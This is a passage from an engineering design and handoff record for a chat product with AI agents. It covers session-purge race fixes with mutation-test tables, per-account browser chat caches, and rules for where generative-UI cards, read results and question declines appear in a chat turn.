   wrote, because the chat's bytes are not on disk and its rows are gone.
   Otherwise nobody owns the file, and it shows to nobody.
6. **One 404 for an odd name form.** `_open_rel` checks the name form
   before the containment check. Windows resolved a missing `a /x` or
   `a../x` outside the root, so a missing file answered 400 and a real one
   answered 404. Now both answer 404.

| Mutation | Tests that fail |
|---|---|
| the chat door skips the new-chat step | 3 |
| the run door skips the new-chat step | 3 |
| every upsert purges, not only a new row | 2 |
| a failed purge still makes the chat | 1 |
| a chat id with a colon is taken | 3 |
| no older batch row in Python | 2 |
| the older match is a suffix, not exact | 2 |
| the SQL rule knows only the actor `batch` | 1 |
| the purge deletes an older batch row | 1 |
| the tree finds a batch file by the actor alone | 1 |
| the purge deletes a file that another session rewrote (fix round 4 made this the rule) | 1 |
| the containment check runs first (Windows only) | 1 |
| the run doors with no stream drop the room check | 1 |
| the run doors with no stream skip the guard | 2 |

**Fix round 4 (HANDOFF H-242, task 689, 2026-11-22).** The round 3 review
of PR #616 found three edges of the new-chat step. Seven R8 tests failed
on the box at `9d0ea8444`: the tests alone, on main `66766ecf9`. The box went offline before the run
after the fix, so pr-check must show them green. The hermetic fences pass.

1. **A room of `None` no longer skips the step** (residual 8). A run door
   read a room of `None` as "not new". `_resolve_room` gives `None` to a
   caller with no email, and when the lookup raises. Now only the internal
   service caller skips the step (`workspace._is_service_caller`). Each
   other caller goes through it, and the step checks for the row under its
   lock. So the step purges a new id, and removes nothing of a chat that
   exists.
2. **The purge deletes a file that the chat began** (residual 9). The lead
   of task 689 decided it on 2026-11-22, in review by the owner through the
   PR. The decision: delete, and do not keep the file with no owner. Another
   session's newest bytes can still hold the chat's text, as a `save_note`
   append of main did. To keep the file with no owner, a row must name the
   chat as the first writer. A new chat can take that id, so such a row
   gives the file back to it. A tombstone is a new mechanism. The delete
   needs none, and it cannot hand one chat's text to another session. The
   cost: the other session loses its later bytes at that path. Fix round 3
   item 5 is gone (`workspace._last_write`).
3. **The check, the purge and the new row are one step** (residual 6).
   `chat.open_new_session` does all of it in one transaction. It takes
   `pg_advisory_xact_lock(hashtextextended('chat_new:' || id, 0))`, and it checks again that
   the tenant has no row. Then it purges and inserts the row.
   `POST /chat/sessions` and the three run doors call it. A door that comes
   second waits on the lock, then finds the row, and purges nothing. A run
   door now makes the row before the run, so no run writes with no row. A
   failed purge or insert answers 503, and the run does not start. The
   mint then finds the row and changes nothing.
4. **One connection for the step.** The sync pool holds 2 + 1 connections
   by default. So the purge runs in the session of the step, and takes no
   second connection. `purge_thread_files`, `session_paths`, `file_history`
   and `purge_files` take that session as `db=`. The step runs its
   transaction inside one `with` block in one worker thread, so a cancelled
   request never leaves the lock held. The store calls go through
   `asyncio.to_thread`. So
   the one session crosses threads, one call after another and never at the
   same time. No code may run two calls on the session at once, for example
   with `asyncio.gather`. A wait for the lock of more than 10 s answers 503.
   Advisory: no test fences the 10 s wait.

Each mutation below turned the hermetic fences of
`tests/unit/test_h227_thread_scope.py` red on the PC, on 2026-11-22. The
home box went offline after the red run on main. So the R8 tests have no
mutation count yet, and pr-check runs them.

| Mutation | Hermetic tests that fail |
|---|---|
| a room of `None` skips the step for every caller again | 1 |
| the purge keeps a file that another session rewrote again | 1 |
| the step takes no advisory lock | 1 |
| the step does not check again for the row under the lock | 2 |
| the purge runs in a session of its own | 1 |
| a failed insert only logs, and the run goes on | 1 |
| the store commits the caller's session | 1 |

A pause hook holds door A in the purge. The
test starts door B only then. The hook is a monkeypatch of the test, and
not product code. So the order is fixed, and the test does not
depend on timing.

A second agent did these checks again on the PC on 2026-11-22, after
the merge of main. Each mutation of the table gave the same count. On the
product files of main `66766ecf9`, the hermetic fence of step 2 fails on its
assert. The fences of steps 1 and 3 fail there on a name that main does not
have. So for steps 1 and 3, the mutations and the R8 tests give the red that
counts. The R8 race test is the only fence of the lock on Postgres.

**Residuals, named.**

1. **`agent-data/` of a shared agent is one folder for the whole
   organization, and so it is a channel between members.** A fact that one
   member's run saves to `agent-data/NOTES.md` reaches the run of each other
   member. The session routes serve `agent-data/` to every session. It is
   older than H-227, and this PR keeps it. To make it per member or per
   thread is a decision about the memory of a shared agent. HANDOFF H-237
   carries it.
2. **A live container of the thread** keeps its mounts of the removed
   folders until it stops.
3. **The member purge of the admin routes deletes private chats and keeps
   their folders** (`routes/admin/members.py`). Only the purged person knew
   those ids. HANDOFF H-237 carries it.
4. **Other state keyed by a chat id** is outside H-227: the room memory
   `room:<id>` and the room stream. A new session with an old id can reach
   it. Its files and file rows are purged (fix round 3).
5. **The Windows dev box only.** NTFS does not tell `OUTPUTS/` from
   `outputs/`. The rules compare the head of a path as the caller wrote it.
   So on a Windows dev box, `OUTPUTS/<thread slug>/x` names the folder of
   that thread, and it passes the rules. Production runs on Linux. There
   that path names another folder, and no route lists it.
6. **Closed by fix round 4 (item 3).** A run door makes the row in the
   step that purges. So no create purges the first files of a run.
7. **The stream door with no thread id** mints the thread `<agent>:<run
   id>` from a run id that the client may choose. It makes no batch run.
   Its documents go in its own thread folder, never in a loose file, so it
   cannot forge an older batch row.
8. **Closed by fix round 4 (item 1).** A room of `None` skips the step only
   for the internal service caller.
9. **Closed by fix round 4 (item 2).** The purge deletes a file that the
   chat began.
10. **A room of `None` checks no room** (older than H-242). The run doors
    skip the room check when `_resolve_room` gives `None`. So a caller with
    no email, or a run while the room layer raises, can run in a chat that
    exists. The step purges nothing of it. A fix refuses such a run.
11. **The second pass of the delete route** runs after the row is gone, with
    no row check and no lock. A new chat with the same id that starts in
    that moment can lose its first files. The pass only logs.
12. **A run with no row.** The internal service caller makes no row, so a
    run of its own on a chat id has none. A run that started before this
    change has none either. A new chat with that id purges its files.
13. **A refused run leaves a row.** The step runs before the run cap and
    the live-run refusal of the stream door. So a refused first run of a
    new chat leaves an empty chat row. The browser makes that row first in
    most cases (`sessions.ts`).
14. **The continue route keeps the two-step form.** The server mints its id
    (`uuid4`), so no client can race it.
15. **Two writers have no new-chat step.** `/copilot/chat` (`main.py`) and the
    upsert of `_store_session_id` in the executor still write chat rows with
    no new-chat step. The web shell no longer calls `/copilot/chat`.

**Verification.**

```bash
eval "$(bash scripts/dev_db.sh --export)"
uv run pytest tests/unit/test_h227_thread_scope.py \
  tests/unit/test_run_data_hygiene.py tests/unit/test_h201_tenant_workdirs.py \
  tests/unit/test_h201_run_context.py tests/unit/test_h201_readers_under_rls.py \
  tests/unit/test_read_attachment.py -q -rs
uv run pytest tests/unit/test_h227_thread_scope.py \
  tests/unit/test_run_data_hygiene.py -m sandbox_docker -rs
```

The `-rs` output must show no skip, except the Windows-only skips.


---

## 23. Chat cache namespaces and multi-account (PR #652)

**Every per-member chat cache in the browser lives in one namespace per account.** The scope `<email>|<orgId>` names the namespace. A switch of accounts deletes nothing. A sign-out of an account clears that account only.

### 23.1 The bug that made this necessary

On 2026-10-05 a DEWiN member opened the Projects AI chat on a shared browser. The rail restored the last chat of the owner, from the Fracktal org. The gateway refused every send with "You are not a participant of this conversation". The refusal was correct, and the member saw only an error.

The cause was one browser-wide key, `cc-chat-sessions`. Each rail restored the newest session of its agent from that key, for every member of the browser.

### 23.2 The rule

1. `lib/sessions.ts` builds every chat key with one helper, `chatKey(kind, id?)`. The key is `cc-chat::<scope>::<kind>[::<id>]`. There are four kinds:
   - `sessions`: the session list.
   - `msgs`: the transcript. It also holds compaction summaries and the replies kept only in the browser.
   - `queue`: the unsent messages.
   - `builder`: the per-app session id of the app builder.
2. The scope comes from `useAccess()`, the one identity source of the client. `scopeFromAccess` holds the rules. `useChatScope` binds the scope.
3. While no scope is bound, every read is empty and no local write occurs. The server copy still syncs.
4. **A switch deletes nothing.** When the bound scope changes to another email, or to the same email in another org, the old namespace stays. A switch back finds it as it was.
5. **A sign-out clears that account only.** `useChatSignOutClear` in `AppShell` binds the clear to the identity, the pattern of `bindIdentity` in `lib/dataCache.ts`. It covers a sign-out button, an expired session, the middleware redirect and the NextAuth sign-out page. The client cannot always tell which account ended. So it clears every namespace of the last bound email, which `cc-chat-last-scope` records.
6. A sign-out needs two answers that agree: NextAuth says nobody is signed in, and an authoritative access answer names nobody. A deploy restart answers `GET /api/auth/me` with a 200 that names nobody, while NextAuth still holds the session. So a deploy restart clears nothing.
   - **Then the client confirms** (round 3). NextAuth's client turns a FAILED session fetch into "unauthenticated" for the life of the page. A deploy that restarts Next and the gateway close together can so satisfy both answers.
   - So before it clears, `confirmSignedOut` asks `/api/auth/session` again, with no cache and a 5 s limit.
   - It clears only on a 2xx whose session names no user. A network error, a non-2xx, a body that does not parse, a timeout or a live session clears nothing.
7. During that restart, a member already seen in the page keeps their scope (`lastMemberScope`). The rails do not move to a new chat.
8. **The caches from before #652 have no owner.** `purgeLegacyChatCaches` deletes them on the first bind. Nothing moves them into a namespace, because nobody can know whose they are.
9. A recovery from a refused chat (`lib/railSessions.ts`) carries only the queue of the current namespace into the composer.

### 23.3 The future account switcher

The owner plans one browser signed in to several accounts at once. **The switcher only changes the bound scope** (`bindChatScope`). It deletes nothing, and each account keeps its chats. **The clear point is the sign-out of one account.** When the switcher can name the account that signed out, it clears that account's namespaces. Until then, the client clears the last bound scope.

⚠️ **`cc-chat-last-scope` is ONE pointer per browser.** It is enough for one signed-in account. The switcher needs one pointer per signed-in session, so that the sign-out of one account can name that account. Replace the pointer when the switcher lands.

**Not built: moving the caches from before #652.** The first bind deletes them, so a queue of unsent text from before #652 is lost once. A softer path is possible. After the server list merges, it moves a legacy entry into the namespace of a member whose own server list holds that session id. It needs a second step after the merge, so it was left out of PR #652.

### 23.4 Fences

`src/lib/railSessions.test.ts`:

- A switch from A to B and back keeps both namespaces exactly.
- B never reads the transcript or the queue of A, even with A's session id.
- A sign-out of A clears every namespace of A, and the namespace of B stays.
- An expiry on a fresh page clears the namespace of the last bound scope.
- The caches from before #652 go on the first bind.
- A deploy restart deletes nothing.
- A sign-out clears nothing until `/api/auth/session` confirms it. A failed or slow confirm clears nothing.
- A grep fails on a raw `cc-msgs`, `cc-queue`, `cc-chat` or `cc-app-builder-session` key anywhere outside `lib/sessions.ts`. Inside that file, every storage call takes a built key.

A new chat cache uses `chatKey`. The grep fence makes a raw key fail.


## 24. Where each element of a turn goes (the placement rule, 2026-10-08)

**This is the placement rule of record.** The owner accepted it on 2026-10-08.
It binds every chat surface: `/chat` and the Projects, Tasks and email rails.
They all draw through `AgentChat`, so one rule covers them.

### 24.1 The report that made it necessary

The owner sent screenshots of the Projects rail. The assistant drew an option
picker, "Which tags should I register on «Metorite»?". Under it, at the end of
the turn, it drew four receipt cards: "Projects", "Vocabulary", "Tasks (10)"
and "Task dataset". The last one was the model's text as it is: a header line
`number | title | status | …` and rows such as `#11 | Task … | To do | todo |
| Bug`.

The owner had to answer the picker, and it "got lost above in the chat". The
owner asked for clear rules, so that the generative UI does not overload the
member.

**The cause.** `MessageBubble.tsx` drew the turn in this order: the trail
(`MarkdownMessage` → `ThinkingContainer`), the answer text, the
generative-UI cards, and then `EmailToolCards`, `TaskToolCards` and
`ProjectToolCards`. Each card file drew a card for EVERY finished tool, a
read or a write. So the receipts of four reads drew after the picker that the
turn asked the member to answer. `task_dataset` had no entry in the card file,
so the generic card drew its text through `Readout`, pipes and all.

### 24.2 The rule

Every element of an assistant turn is one of four kinds.

1. **NEEDS THE MEMBER** — a confirmation card, an option picker, a form,
   `ask_questions`. It stays in the flow, in order. While it waits, a compact
   bar above the composer names it, so it can never scroll out of view. The
   bar shows only while the element is out of view, and a press scrolls to
   it. Answering the element removes the bar. The bar reuses the "1 of N"
   confirmation queue and adds no state of its own.

   **Amended 2026-11-27 (§24.11, D234).** With `WAITING_DOCK_ORGS` on, the bar
   becomes the dock. The element draws in the dock above the message box until
   the member answers or declines it, and the thread keeps one line at its old
   place. With the flag off, this rule holds as written.

   ~~**Exception: a reply card and a draft pin above the composer** (owner
   report, 2026-10-22).~~ **Withdrawn by the owner, 2026-10-23.** On a
   phone the pinned card covered the chat, and a declined question stayed
   stuck above the box. No card pins now. §24.10 holds the rules that
   replace the exception.
2. **EVIDENCE** — the result of a READ. Examples are `projects_tree`,
   `vocabulary`, `list_tasks`, `find_tasks`, `task_detail`, `task_dataset`,
   `project_summary`, `my_work`, and the email and Tasks reads. It draws
   INSIDE the working trail, under the step that made it, closed by default.
   It never draws as a card after the answer.
3. **THE RESULT OF A WRITE** — done, part done, unknown, refused, cancelled.
   It draws compact, in the flow, after the answer text.

   **Amended 2026-12-07 (§24.12).** It draws at its place in the turn, before
   the final answer text, and never after it.
4. **THE ANSWER ITSELF** — a card the model chose to draw: a plan, a board, a
   report, a table. At most ONE for an answer, after the text. A list of fewer
   than six items stays Markdown, with no card.

**Amended 2026-12-09 (§24.13, task 5843).** With `CHAT_STEP_NARRATION_ORGS`
on, a turn has a fifth kind, the STEP LINE: a short line of text between two
steps. It shows in the flow while the run works, and it folds into the trail
after the answer. With the flag off, the four kinds above hold as written.

### 24.3 What is built

| Part | Where | What it does |
|---|---|---|
| The one map | `src/lib/chatPlacement.ts` | `PLACEMENT` gives each tool name a kind. The card files and the trail read it, and none of them guesses from a name. `genUiPlacement` reads a generative-UI SPEC: a `request_id`, a form, a picker, a plan to submit or a button make it an ask. |
| Evidence in the trail | `ThinkingContainer.tsx` `ToolStepRow`, `evidenceFor` | `MessageBubble` hands each step its receipt from the card files (`projectEvidence`, `taskEvidence`, `emailEvidence`). A step with a receipt shows its chevron at rest. Open, it draws the receipt in place of the raw arguments and output. `InStepContext` takes the dismiss control off a card in a step. |
| The flow | `ProjectToolCards`, `TaskToolCards`, `EmailToolCards` | Each draws only the writes, and a view that failed. A read is not drawn there. |
| The pin | `src/lib/askPin.ts`, `src/components/AskPin.tsx`, `AgentChat.tsx` | `pendingAsk` reads the confirmation queue, the question cards and the newest turn's generative-UI ask. An element in the thread carries `data-chat-ask`. The bar watches it with an `IntersectionObserver` and shows while it is out of view. |
| The dataset table | `src/lib/datasetTable.ts`, `DatasetView` in `ProjectToolCards.tsx` | Both shapes of `task_dataset` (the rows and the groups) draw through the `dataGrid` template, with each column named by its card label, no «mark», and no line meant for the model. |

**When the pin goes.** A confirmation or a question leaves the bar when the
member answers it. A BLOCKING generative-UI ask has a `request_id`. It waits
only while the run is live and the member has not answered it. So a run that
ends without an answer clears it. A non-blocking ask is answered by a new chat
message, so it waits only while its turn is the newest message.

**A tool the map does not name.** In `ProjectToolCards`, it counts as a read
and draws in its step. The two fences below keep every tool a card file draws
named, so only a tool from a newer server can land there. A hidden receipt is
the smaller harm.

**The other reads.** Only `task_dataset` printed a pipe table. Every other
Projects read prints `·`-separated rows, which `Readout` already draws as UI.
The groups shape of `task_dataset` (`key · value · n`) now draws as a table
too.

### 24.4 What the agents are told

⚠️ **Changed on 2026-10-09 (§25).** The Projects and email agents no longer
carry the section. Each one holds `emit_generative_ui`, so each one reads
`PLACEMENT_RULE` from the injected directive, exactly once. A second copy
cost every model request its tokens. Three agents still carry the section,
word for word: `agent-crm`, `agent-whatsapp-assistant` and
`agent-orchestrator`. The same change can drop it there too. The section says:

- The chat shows each read under its step. So never draw a read's result
  again as a card.
- Give a list the member asked for once. A long one can be the one card.
- Draw one card for an answer, at most, after the text.
- A list of fewer than six items stays a Markdown list.
- A confirmation, a form or a picker is not the answer card.

The injected UI directive (`acb_skills/addendum.py` `ui_first_directive`)
reaches every agent that holds `emit_generative_ui`. Both its variants end
with the same rule, `PLACEMENT_RULE`.

The Projects agent no longer says "Prefer a card for a list of things". The
email agent shows a list the member asked to see as ONE `present_email_groups`
board, because the reads are now closed in the trail.

### 24.5 Several new tags, types or statuses

**BUILT 2026-10-08 for tags and types (H-273, branch `projects-vocab-batch`).**
`create_tags(project_id, tags)` and `create_types(project_id, types)` take
the words in ONE call. They use the rows card of
`request_confirmation(rows=…)` (#691), as `create_tasks` does: ONE card with
a checkbox for each word.

- **One helper, two kinds.** `forms.py` `_VocabKind` holds what differs: the
  row keys, the route and the words. `_vocab_plan` does every read before the
  card, and `_vocab_write` does the writes after it. Each tool calls
  `_confirm` itself, so the source fence of the one card door still sees it.
- **A row means what the single tool's argument means.** A tag row takes
  `name`, `color` and `description`, as `create_tag` does. A type row takes
  `name`, `icon`, `color` and `is_epic`, as `create_type` does. A plain name
  is a row too. An organization-wide word, and the default type, stay with the
  single tool, one call each.
- **Before the card.** Four faults stop the batch, and nothing is drawn: a
  duplicate name in the batch, an unknown key, more than `MAX_BATCH` rows, and
  a card that `_fits_on_card` refuses. A name that the project has already starts unticked, and
  its hint gives the reason. An organization-wide match says that a tick adds a
  copy for this tree (D-PM-16).
- **After the card.** The tool writes exactly the ticked rows, in the card's
  order, with one POST each to the route of `create_tag` or `create_type`. An
  id that the card did not offer writes nothing (`FORGED_ROWS`).
- **The server decides (§16 of `projects_agent_parity.md`).** The tool reads
  no permission and decides none. A refusal of the route, a 403 or a 409, is
  quoted in the receipt for its row. A row that fails does not stop the next
  row, and nothing raises after the first write.
- **The receipt.** For each word made, it prints `- tag «name» · facts` and
  then `  tag_id: <uuid>`. Each fact is fenced with `data()`. Then it prints a
  `failed:` or `unknown:` line for each row that failed, a `stopped:` line and
  the rows left out. `BatchReceiptCard` draws a
  tag as the tag pill and a type as a plain pill.

**Statuses are not built.** The status route inserts a second lane with the
same name, and each lane needs its own position and the server's `may_edit`
first. That is more than a few lines on the helper, so HANDOFF H-274 carries
it. Until then, the Projects agent calls `create_status` once for each new
status, one after another.

### 24.6 Fences (R7)

| Rule | Fence |
|---|---|
| Every tool a card file draws is classified | `src/lib/chatPlacement.test.ts` |
| Every `skill-projects` tool is classified, and a class A tool is evidence (or an answer for a view), a class B or C tool a write | `tests/unit/test_chat_placement_classes.py` |
| An email tool that sends, writes to the provider or destroys is never evidence | `tests/unit/test_chat_placement_classes.py` |
| A read draws in its step, and a write in the flow. The owner's turn has four steps that open, and no read card | `src/lib/chatPlacement.test.ts` |
| The pin shows for a waiting element, and an answer, a run end or a later message clears it | `src/lib/askPin.test.ts` |
| `task_dataset` draws as a table, with no pipe and no mark | `src/lib/datasetTable.test.ts` |
| Three agents carry the one section, word for word. The Projects and email agents do not, and their built instructions hold `PLACEMENT_RULE` exactly once (§25) | `tests/unit/test_chat_placement_instructions.py` |
| The injected directive ends with the rule | `tests/unit/test_genui_proactive_directive.py` |
| At most one answer card per answer, and no card that repeats a read | `evals/projects_ops/checkers.py` `one_answer_card`, `no_read_recarded`, held by `tests/unit/test_projects_ops_eval.py` |
| Several new tags or types are ONE card with a checkbox for each, and the server decides each row (H-273) | `tests/unit/test_projects_create_vocab.py`, `test_projects_field_parity.py` (the row exception), eval task PO-11 |

**Advisory.** A receipt in a step stays mounted after the member opens it,
so a closed step keeps what the member did in it. Nothing tests that, because
the markup tests cannot change state.

Nothing tests the "at most one card" rule in the UI itself. The chat draws
every card the model emits, and the instructions and the eval hold
the count. Nothing tests the bar's in-view check, because it needs a browser.
The visual review (24.7) looked at it.

### 24.7 The visual review

The rig streamed the owner's turn into `/chat` and into the Projects rail, in
dark, light and at 390px, before and after the change.

- **Before.** The four receipts drew under the picker. In the rail at 1440 and
  at 390, the picker scrolled out of view, and "Task dataset" showed the pipe
  dump.
- **After.** The trail is one closed line, "Read 3 items, ran 1 search". The
  answer text and the picker sit at the bottom, in view with no scroll. Opened,
  each read sits under its step, and the dataset is a table. When the member
  scrolls up to read the steps, the bar "Waiting for your choice" shows above
  the composer.

It found one defect, now fixed: the picker's and the form's titles showed the
«marks». They now draw through `GenUiText`, and the bar's title through
`unfenced`.

### 24.8 Follow-ups of #716 and #735: the data in a turn

A review of the chat's data after #716 and #735 found six defects. This
section records each one and its fix. The placement rule (24.2) does not
change.

| # | Defect | Fix |
|---|---|---|
| 1a | The dataset table showed a raw category ("in_progress", "todo") in its own column, beside the status. | `lib/dataGridLayout.ts` gives each column a kind. A status is its chip, and a category is its readable label (`categoryLabel`). A category column that `task_dataset` names hides when a status column is there, and its cell gives the status chip its colour. A column that a model names "Category" is text, and it always shows. |
| 1b | In the Projects rail, the title wrapped one word per line, and the last column was cut with no cue. | The title has a least width of 10rem and wraps. A box narrower than the sum of the least widths draws stacked rows: the number and the title, then chips and labelled facts. A wider table that overflows shows "More columns to the right". |
| 2 | A board card put the priority chip beside the title, so a long title wrapped one word per line. | The title has the card's whole width. The chip, the assignees and the due date sit under it. |
| 3 | The email and CRM reads drew the tool's text as it is, with `id=<uuid>` in it. | They draw through the one `Readout`, now `components/Readout.tsx`. A `•` row is an item, and a `• key: value` row is a labelled fact. `withoutIds` removes an `id=`, and a `[kind]` is a chip. The CRM reads draw in their step (`crm/CrmEvidence.tsx`). |
| 4 | `task_detail` drew "Priya (priya@x.io)" as one label, with "P(" as its initials. | `personOf` splits the name from the address. The chip shows the name, and its tooltip holds the address. |
| 5 | The templates drew text at `fontSize: 11` to `14`, in px, so the text did not follow the density. | `lib/typeScale.ts` holds the type scale in rem. Each template takes its size from it. |
| 6 | `ChoiceBlock` and `CodeBlock` used raw palette classes. | They use tokens. The palette budget of `MarkdownMessage.tsx` went from 7 to 0. |

**The data of a column.** `task_dataset` sends a kind for each column, from
its card key (`lib/cardFields.ts`). A template the model draws sends labels
only. Then a column takes the kind of its card label (`kindForLabel`), so
"Status" is a chip and "Assignees" is a person chip. A task or a project
label stays text, because a label carries no link.

**Fences (R7).**

| Rule | Fence |
|---|---|
| The column rules and the width where the rows stack | `src/lib/dataGridLayout.test.ts` |
| A category draws as its label, and never as its key | `src/lib/dataGridLayout.test.ts`, `src/lib/datasetTable.test.ts` |
| The email and CRM reads show no id, and label each fact | `src/components/readoutEmailCrm.test.ts` |
| A CRM read is evidence, and a CRM write is a write | `tests/unit/test_chat_placement_classes.py` |
| An assignee is a person chip, and the board title has the card's width | `src/components/personChips.test.ts` |
| No template file sets a font size in px | `src/lib/typeScale.test.ts` |

**Advisory.** No test reads the "More columns to the right" cue, because it
needs a real layout. The visual review looked at it.

### 24.9 A card keeps its place in the stream (2026-10-09)

**Status: 🔨 BUILT on branch `email-chat-forward-links`, not merged.**

The owner clicked an option of an orchestrator picker, and "it doesn't seem
to do anything". The production log showed that `respond-input` answered 200
and that the run finished 6 s later. A browser replay
(`e2e/genui-option-picker.spec.ts`) found two causes in what the chat drew.

1. **The lock did not show.** Each option of `optionPicker` had the motion
   `ccFadeUp … both`. A `both` fill keeps the last frame, `opacity: 1`, and an
   animation value wins over the inline `opacity: 0.5`. So no option dimmed,
   and no word said that the answer went.
2. **The follow-up drew above the card.** `MessageBubble.tsx` drew all the
   text of the turn first and the generative-UI cards after it. The words
   that the run wrote after the click went between the old answer and the
   card, out of the member's view.

The rule, which this section adds beside §24.2 rule 1 and which leaves the
text of §24.2 as it is: **an element that needs the member stays in the order
the turn streamed, and text that came after it draws below it.**

- Each `generative_ui` event carries `segmentCutoff`, the count of text
  segments when it arrived. The live hook, the chat proxy and the gateway
  fold (`chat_fold.py`) stamp it the same way, so a reload keeps the order.
- `genUiFlow` in `lib/chatPlacement.ts` turns the stamps into text and card
  blocks. A stamped card is in the flow from the moment it arrives, so the
  follow-up never remounts it and its choice stays on screen.
- A picked option shows at once: `aria-pressed`, a check mark, the other
  options dimmed, and a "Sent" badge. A picker with no handler takes no click
  and says why.
- The `ask_questions` card sends the answer as a message on a 4xx, as the
  picker does. The bubble memo compares `onHitlRespond`, so a bubble never
  keeps a stale handler.
- A recommended option shows the word **Recommended** on the shared `Badge`,
  in the `warning` tone, in the picker, the comparison and the question card.

Fences: `chatPlacement.test.ts` (the blocks, the order, the memo),
`genUITemplates.test.ts` and `elicitationCard.test.ts` (the word, the toggle,
the motion), and `e2e/genui-option-picker.spec.ts` (each click path in a real
browser, with 200 and with 409).

**Review round 1 (2026-10-09).**

- **A cached turn keeps its text** (P1-a). The local cache kept the stamps and
  not the segments, so the flow drew the cards and dropped the answer. Now
  `genUiFlow` answers `null` (the old layout) for a turn with no segment, and
  the cache keeps the segments of a turn whose card is stamped, under 32,000
  characters (`segmentsForCache`). The cache has no byte budget, and a quota
  error skips the whole write.
- **A card before the first text is stamped `0`** (P2-c). It had no stamp, and
  drew after all the text. All three writers stamp it now.
- **One slot for the cards** in both layouts, so a card keeps its place in the
  tree when the first text arrives after it.
- **An answered picker stays answered** (P2-c). `emit_generative_ui` returns
  its `request_id` with the answer, and the chat reads the turn's tool results
  (`lib/askAnswers.ts`). This session's own answers, and an answer that a
  `confirmation_resolved` event names, count too. A card with an answer draws
  as sent and takes no click after any remount or reload. A timed-out or
  cancelled card stays open, and a click on it goes out as a message.

⚠️ **Not done here.** `AgentChat`'s history read compares the server rows with
the messages of its first render, so a slow read can replace a live turn. The
replay hit that race on a cold compile.

### 24.9.1 A card of questions says why Submit is off (2026-10-17)

**The report.** The owner got a card of two questions from the Projects
assistant. The first question took typed text, and the second took a pick.
The owner picked an option, and Submit stayed off. The owner wrote "even
after selecting, i cant submit."

**The cause.** The pick counted. A replay in a real browser showed the option
pressed and the right answer in the post. Submit stayed off because the first
question had no answer, and the card did not say so.

**The rule.** The card never blocks Submit without a reason.

- The line beside Submit names each question that blocks it, for example
  "Answer Target deadline to submit." Submit points at that line with
  `aria-describedby`.
- After the first answer, each question that still blocks Submit shows
  "Needs an answer".
- A question with `"required": false` never blocks Submit, and it shows
  "Optional". The tool and the bridge of the executor send that key only when
  the model sets it to false.
- The answer that the run gets does not change. An option that the member did
  not pick never goes out.

Fences: `elicitationAnswer.test.ts`, `elicitationCard.test.ts`,
`e2e/genui-option-picker.spec.ts` and `tests/unit/test_ask_questions_text.py`.

### 24.9.2 A member can say Not now to a card (2026-10-18)

**The request.** The owner got a CRM question card about revenue, and Submit
stayed off until an answer. The owner wrote: "if I don't want to answer a
question for some reason, I should be allowed to turn off the card. The agent
should take it as input that the user does not want to answer the question at
the moment and might want to do something else later on."

**The rule.** Each card that parks a run has a way out that is not an answer
and not a stop.

- The question card, the form card and the option picker show "Not now"
  beside Submit, and an X in the title row. The X has the name "Not now".
  `components/NotNow.tsx` is the one control. The plan card keeps Cancel, and
  Cancel sends the same decline.
- The chat sends `{"declined": true, "answer": ""}` to
  `POST /agent/respond-input`. The BFF route and the gateway refuse a decline
  that has an answer, and a `declined` that is not a boolean. The route
  refuses a decline from another account, as it refuses an answer (WS-51 S2).
- The parked run continues. The run does not stop. `ask_tools.declined_text`
  gives the model the tool result. It tells the model these things:
  - The member chose not to answer now.
  - Do not ask the question again in this reply.
  - Where the question states a default, continue with that default, and
    tell the member in one line what you assumed.
  - Where the question states no default, do not act on the question or on
    anything that depends on it. Do only the work that does not depend on
    it, or stop and let the member lead. Tell the member in one line what
    you did not do.
  - The member can come back to it later.
- **A decline is never an answer.** Only a default that the question states
  counts. A CRM card states one in its "Use the default" option. Any other
  card states one only in its own `default` field. A recommended option is
  not a default. For example, "Archive the 8 done tasks?" with Yes
  recommended, then Not now, must not lead to an archive (review of #1152).
- **The member sees each default that a decline can use.** The card draws
  "If you skip: <default>" in muted words under the question. All three
  paths of `ask_questions` and the executor's bridge read the `default` key
  through `ask_tools.card_default`. The decline text names only those
  words. A declined card with a default reads "Not answered · Metorite uses
  <default> for now." Any other declined card reads "You can ask again
  later."
- The plan card's Cancel tells the model that the member cancelled the plan.
  The run created nothing, and the model does not propose the plan again unless
  the member asks for it (`forms.declined_plan`).
- A decline that lands while the run parks closes the durable row, as any
  other decline does. It never records an empty answer.
- A CRM card also tells the model to send `@default`. That keeps the question
  away from the member for 24 hours, in Redis. This is the cheap durable
  record. A general "asked and declined" record needs a new state in
  `chat_pending_ask`, which needs a migration. This change adds none.
- The card then locks, and it reads "Not answered · You can ask again later."
  It is never an error. A generative-UI card keeps that state after a reload,
  because its tool result records `declined: true` (`lib/askAnswers.ts`).
- A decline of a card whose run ended closes the durable row and starts no
  run. The member chose to do something else. A second answer to that card
  gets a 409.
- The shared instructions tell each agent not to ask a declined question again
  in the conversation, unless the member brings up the topic
  (`acb_skills.addendum`).
- WhatsApp shows no cards. Its run refuses a question card at once (WS-47
  WAC-3), so no question waits there. A typed "not now" is a message that the
  model reads. No change was necessary.

Fences: `tests/unit/test_question_decline.py`, `declineAnswer.test.ts`,
`notNow.test.ts`, `elicitationCard.test.ts`, `askAnswers.test.ts` and
`e2e/genui-option-picker.spec.ts`.

### 24.10 Where a card sits on the screen (owner report, 2026-10-23)

**The answer: a card never pins above the message box.** Every card draws in
the thread and scrolls with it. Only a one-line status may sit outside the
thread.

**Amended 2026-11-27 (§24.11, D234).** With `WAITING_DOCK_ORGS` on, this
answer holds for every card that does NOT wait. A card that waits on the
member draws in the dock above the message box. The rules C1, C2, C3, C6 and
C8 and the pin test below change as each dated note says. With the flag off,
they hold as written.

**The report.** The owner wrote an email reply over chat on a phone. Three
things went wrong:

- The approval card pinned above the box. It took most of the screen, and
  the chat behind it did not scroll.
- The owner declined a question. The "Not answered" card stayed stuck above
  the box for the rest of the run.
- The owner typed the answer to a question. It went as a steer, so the run
  waited on the question for minutes.

**The test for a pin.** An element may sit outside the thread only when all
three of these are true. *Amended 2026-11-27 (§24.11):* the dock is the one
exception to this test, and only for a card that waits on the member.

1. It is one line on a phone.
2. It tells the state of the run, or it points to an element in the thread.
3. It goes away by itself when its state ends.

The ask bar (`AskPin`), the run status row and the caption under the box
pass. A card fails the first test, so it goes in the thread.

**The rules.**

- **C1 — The box area holds the member's own input.** The form under the
  thread holds the box, its controls, the status row, the ask bar and one
  notice. It draws no card. The Todos panel opens folded on a phone, and its
  one line names the step that runs now. *Amended 2026-11-27 (§24.11):* with
  the dock on, the dock is the one card in this area.
- **C2 — A card that waits draws at the foot of the live turn.** It draws
  after the last message of the thread, so a steer that the member sent
  sits above it. When it is out of view, the ask bar names it, and a press
  scrolls to it. This is the only pin. *Amended 2026-11-27 (§24.11):* with the
